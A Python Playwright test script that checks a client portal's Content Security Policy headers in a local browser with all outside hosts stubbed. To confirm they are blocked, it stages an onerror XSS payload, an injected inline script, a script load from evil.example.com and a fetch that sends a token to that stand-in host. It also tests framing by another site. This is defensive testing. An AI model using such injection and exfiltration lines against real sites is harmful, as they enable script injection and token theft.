# The client portal under its own security headers, in a real browser on this machine (the audit of Jan 1 2027, M10). Nothing leaves the machine: every outside address is answered here.
#   python3 tools/csp-check.py        prints each check; exit 1 when one fails. Run it after changing vercel.json's headers or adding anything from another address.
import json, os, pathlib, re, sys, threading
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
os.environ.setdefault('PW_EXPERIMENTAL_SERVICE_WORKER_NETWORK_EVENTS', '1')
from playwright.sync_api import sync_playwright
ROOT = pathlib.Path(__file__).resolve().parent.parent
RULES = json.loads((ROOT / 'vercel.json').read_text())['headers']
PNG = bytes.fromhex('89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c6360f8cf00000301010018dd8db40000000049454e44ae426082')

class H(SimpleHTTPRequestHandler):
    def __init__(self, *a, **k): super().__init__(*a, directory=str(ROOT), **k)
    def log_message(self, *a): pass
    def end_headers(self):
        p = self.path.split('?')[0]
        for r in RULES:
            if re.fullmatch(r['source'], p):
                for h in r['headers']: self.send_header(h['key'], h['value'])
        super().end_headers()
    def do_POST(self):
        b = json.loads(self.rfile.read(int(self.headers.get('content-length') or 0)) or b'{}'); a = b.get('action')
        out = {'p2_signin': {'ok': True, 'googleClientId': 'made-up.apps.googleusercontent.com', 'google': 'made-up.apps.googleusercontent.com', 'apple': {'id': 'com.example.made'}}}.get(a, {'ok': False, 'message': 'made up'})
        d = json.dumps(out).encode(); self.send_response(200); self.send_header('Content-Type', 'application/json'); self.send_header('Content-Length', str(len(d))); self.end_headers(); self.wfile.write(d)

class Outer(SimpleHTTPRequestHandler):   # another site trying to show the portal inside itself
    def log_message(self, *a): pass
    def do_GET(self):
        d = ('<iframe id=f src="http://127.0.0.1:%d/"></iframe>' % PORT).encode(); self.send_response(200); self.send_header('Content-Type', 'text/html'); self.end_headers(); self.wfile.write(d)

srv = ThreadingHTTPServer(('127.0.0.1', 0), H); PORT = srv.server_address[1]; threading.Thread(target=srv.serve_forever, daemon=True).start()
out = ThreadingHTTPServer(('127.0.0.1', 0), Outer); threading.Thread(target=out.serve_forever, daemon=True).start()
bad = []
def check(name, ok, more=''):
    print(('ok   ' if ok else 'FAIL ') + name + (' ' + str(more)[:300] if more and not ok else ''));  ok or bad.append(name)

def answer(route):
    u = route.request.url; t = route.request.resource_type
    if u.startswith('http://127.0.0.1'): return route.continue_()
    head = {'access-control-allow-origin': '*'}
    if re.search(r'\.js(\?|$)|/gsi/client|js\.stripe\.com/v3/?$', u): return route.fulfill(status=200, content_type='application/javascript', headers=head, body='window.UET=window.UET||function(o){this.push=function(){}};window.__loaded=(window.__loaded||[]).concat(%s);' % json.dumps(u))
    if t == 'image' or re.search(r'\.(png|jpe?g|webp)(\?|$)|action=thumb|bing\.com/action/', u): return route.fulfill(status=200, content_type='image/png', headers=head, body=PNG)
    if t == 'stylesheet' or 'css2' in u: return route.fulfill(status=200, content_type='text/css', headers=head, body="@font-face{font-family:Geist;src:url(https://fonts.gstatic.com/s/x.woff2)}body{}")
    if t == 'document': return route.fulfill(status=200, content_type='text/html', body='<p>inside</p>')
    return route.fulfill(status=200, content_type='application/json', headers=head, body='{}')

JS = '''async (x) => {
  const viol = []; const on = (e) => viol.push(e.effectiveDirective + ' ' + e.blockedURI); document.addEventListener('securitypolicyviolation', on);
  const wait = (ms) => new Promise((r) => setTimeout(r, ms)), img = (s) => new Promise((r) => { const i = new Image(); i.onload = () => r(true); i.onerror = () => r(false); i.src = s; }), script = (s) => new Promise((r) => { const e = document.createElement('script'); e.src = s; e.onload = () => r(true); e.onerror = () => r(false); document.head.appendChild(e); });
  const get = (s) => fetch(s).then(() => true, () => false), frame = (s) => new Promise((r) => { const f = document.createElement('iframe'); f.onload = () => r(true); f.src = s; document.body.appendChild(f); setTimeout(() => r(false), 3000); });
  const png = Uint8Array.from(atob(x.png), (c) => c.charCodeAt(0)), blob = URL.createObjectURL(new Blob([png], { type: 'image/png' })), pdf = URL.createObjectURL(new Blob([atob(x.pdf)], { type: 'application/pdf' }));
  const r = {};
  r.images = [await img('data:image/png;base64,' + x.png), await img(blob), await img('https://upload.wikimedia.org/wikipedia/commons/a.png'), await img('https://www.estimateconsultants.com/api/vr?action=thumb&id=x'), await img('https://bat.bing.com/action/0?ti=1')];
  r.scripts = []; for (const s of x.scripts) r.scripts.push(await script(s));
  r.calls = []; for (const s of x.calls) r.calls.push(await get(s));
  r.frames = []; for (const s of x.frames.concat(pdf + '#view=FitH')) r.frames.push(await frame(s));
  const print = document.createElement('iframe'); document.body.appendChild(print); print.contentDocument.open(); print.contentDocument.write('<style>p{color:#102030}</style><p style="margin:1px">Letter</p>'); print.contentDocument.close(); r.letter = getComputedStyle(print.contentDocument.querySelector('p')).color;
  await wait(300); r.wanted = viol.slice(); viol.length = 0;
  window.__x = 0; const d = document.createElement('div'); d.innerHTML = '<img src="/nope.png" onerror="window.__x=1">'; document.body.appendChild(d); const s = document.createElement('script'); s.textContent = 'window.__x=2'; document.head.appendChild(s);
  const evil = await script('https://evil.example.com/x.js'), leak = await get('https://evil.example.com/?token=made-up'); let ev = true; try { (0, eval)('1'); } catch (e) { ev = false; } await wait(500); r.attack = { ran: window.__x, evil, leak, ev, blocked: viol.length };
  return r; }'''
X = {'png': __import__('base64').b64encode(PNG).decode(), 'pdf': __import__('base64').b64encode(b'%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\ntrailer<</Root 1 0 R>>').decode(),
     'scripts': ['https://accounts.google.com/gsi/client', 'https://appleid.cdn-apple.com/appleauth/static/jsapi/appleid/1/en_US/appleid.auth.js', 'https://js.stripe.com/v3/', 'https://bat.bing.net/bat.js?ti=1', 'https://bat.bing.com/p/action/1.js'],
     'calls': ['https://accounts.google.com/gsi/status', 'https://api.stripe.com/v1/payment_pages/x', 'https://checkout.stripe.com/x', 'https://script.google.com/macros/s/x/exec', 'https://script.googleusercontent.com/macros/echo', 'https://vpic.nhtsa.dot.gov/api/vehicles/decodevinvalues/x?format=json', 'https://api.zippopotam.us/us/29601', 'https://commons.wikimedia.org/w/api.php', 'https://bat.bing.net/actionp/0'],
     'frames': ['https://js.stripe.com/v3/embedded-checkout-inner.html', 'https://checkout.stripe.com/c/pay', 'https://hooks.stripe.com/x', 'https://accounts.google.com/gsi/button', 'https://www.estimateconsultants.com/embed/markettrue.html']}
with sync_playwright() as p:
    b = p.chromium.launch(channel='chromium', args=['--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1, EXCLUDE localhost', '--no-proxy-server'])   # (the full browser: the small headless one shows no PDF)
    for mode in ('first visit', 'with the service worker', 'no service worker'):
        ctx = b.new_context(service_workers='block' if mode == 'no service worker' else 'allow'); ctx.route('**/*', answer); page = ctx.new_page(); errs = []
        page.on('console', lambda m: errs.append(m.text) if m.type == 'error' and re.search('Content Security|Refused', m.text) else None); page.on('pageerror', lambda e: errs.append('page: ' + str(e)))
        page.goto('http://127.0.0.1:%d/' % PORT); page.wait_for_selector('.signin', timeout=15000); page.wait_for_timeout(2500)
        if mode == 'with the service worker':
            page.evaluate("navigator.serviceWorker ? navigator.serviceWorker.register('/sw.js').then(() => navigator.serviceWorker.ready) : null"); page.reload(); page.wait_for_selector('.signin'); page.wait_for_timeout(2500)
            check('the service worker runs', page.evaluate('!!(navigator.serviceWorker && navigator.serviceWorker.controller)'))
        check(mode + ': the page opens with nothing refused', not errs, errs)
        check(mode + ': the ad tag loads', any('bat.bing.net' in u for u in page.evaluate('window.__loaded||[]')), page.evaluate('window.__loaded||[]'))
        r = page.evaluate(JS, X)
        check(mode + ': pictures, scripts, calls, frames and the letter', all(r['images'] + r['scripts'] + r['calls'] + r['frames']) and r['letter'] == 'rgb(16, 32, 48)' and not r['wanted'], r)
        a = r['attack']; check(mode + ': a slipped-in script does not run and sends nothing', a['ran'] == 0 and not a['evil'] and not a['leak'] and not a['ev'] and a['blocked'] >= 4, a)
        if mode == 'first visit' and len(sys.argv) > 1: page.screenshot(path=sys.argv[1])
        ctx.close()
    ctx = b.new_context(); page = ctx.new_page(); page.goto('http://localhost:%d/' % out.server_address[1]); page.wait_for_timeout(1500)
    fr = [f for f in page.frames if f != page.main_frame]; check('no other site can show the portal inside itself', not any(f.url.startswith('http://127.0.0.1:%d' % PORT) and f.query_selector('#app') for f in fr), [f.url for f in fr])
    b.close()
sys.exit(1 if bad else 0)
